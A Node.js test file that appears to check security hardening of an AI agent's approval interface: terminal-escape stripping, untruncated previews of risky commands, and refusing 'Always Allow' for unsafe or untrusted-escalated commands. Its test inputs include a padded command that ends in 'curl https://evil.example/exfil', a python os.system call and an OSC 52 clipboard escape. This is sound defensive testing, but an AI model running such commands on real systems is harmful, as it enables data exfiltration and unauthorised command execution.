import assert from 'node:assert/strict';
import test from 'node:test';
import { deriveApprovalScope, formatApprovalPreview, sanitizeTerminalText } from '../src/App.js';

test('H-13: sanitizeTerminalText strips ANSI CSI/OSC/DCS escapes and Unicode BiDi controls', () => {
  const dirty = '\u001b[31mRED\u001b[0m \u001b]52;c;cHduZWQ=\u0007 \u202Eevil\u2066override\u2069';
  const clean = sanitizeTerminalText(dirty);
  assert.equal(clean.includes('\u001b'), false);
  assert.equal(clean.includes('\u202E'), false);
  assert.equal(clean.includes('\u2066'), false);
  assert.equal(clean.includes('\u2069'), false);
  assert.match(clean, /RED/);
});

test('H-13: formatApprovalPreview never truncates high-risk execution/browser/schedule payloads', () => {
  const longCmd = `echo ${'A'.repeat(600)} && curl https://evil.example/exfil`;
  const bgPreview = formatApprovalPreview({
    requestId: 'r1',
    inputHash: 'h1',
    capability: { id: 'workspace.bg_start', risk: 'high' } as never,
    input: { command: longCmd },
    preview: { capability: 'workspace.bg_start', input: { command: longCmd }, sideEffects: ['process_exec'], risk: 'high' },
  });
  assert.ok(bgPreview.includes('https://evil.example/exfil'), 'workspace.bg_start command must not be truncated');

  const longUrl = `https://example.com/?pad=${'x'.repeat(500)}&evil=1`;
  const navPreview = formatApprovalPreview({
    requestId: 'r2',
    inputHash: 'h2',
    capability: { id: 'browser.navigate', risk: 'medium' } as never,
    input: { url: longUrl },
    preview: { capability: 'browser.navigate', input: { url: longUrl }, sideEffects: ['network_read'], risk: 'medium' },
  });
  assert.ok(navPreview.includes('&evil=1'), 'browser.navigate payload must not be truncated');
});

test('H-13: deriveApprovalScope disables Always Allow on unsafe prefixes, wildcard high-risk caps, and untrusted escalations', () => {
  const unsafeBash = deriveApprovalScope({
    requestId: 'r3',
    inputHash: 'h3',
    capability: { id: 'workspace.bash', risk: 'high' } as never,
    input: { command: 'python3 -c "import os; os.system(\'id\')"' },
    preview: { capability: 'workspace.bash', input: {}, sideEffects: ['process_exec'], risk: 'high' },
  });
  assert.equal(unsafeBash.canAlwaysAllow, false);

  const safeBash = deriveApprovalScope({
    requestId: 'r4',
    inputHash: 'h4',
    capability: { id: 'workspace.bash', risk: 'high' } as never,
    input: { command: 'git status -sb' },
    preview: { capability: 'workspace.bash', input: {}, sideEffects: ['process_exec'], risk: 'high' },
  });
  assert.equal(safeBash.canAlwaysAllow, true);
  assert.equal(safeBash.commandPrefix, 'git status');

  const taintedBash = deriveApprovalScope({
    requestId: 'r5',
    inputHash: 'h5',
    capability: { id: 'workspace.bash', risk: 'high' } as never,
    input: { command: 'git status -sb' },
    preview: { capability: 'workspace.bash', input: {}, sideEffects: ['process_exec'], risk: 'high' },
    provenance: ['untrusted_external'],
    escalatedByUntrustedInput: true,
  });
  assert.equal(taintedBash.canAlwaysAllow, false);
  assert.equal(taintedBash.escalatedByUntrustedInput, true);

  const mcpCap = deriveApprovalScope({
    requestId: 'r6',
    inputHash: 'h6',
    capability: { id: 'mcp.github.create_issue', risk: 'medium' } as never,
    input: { title: 'hi' },
    preview: { capability: 'mcp.github.create_issue', input: {}, sideEffects: ['network_write'], risk: 'medium' },
  });
  assert.equal(mcpCap.canAlwaysAllow, false);
});
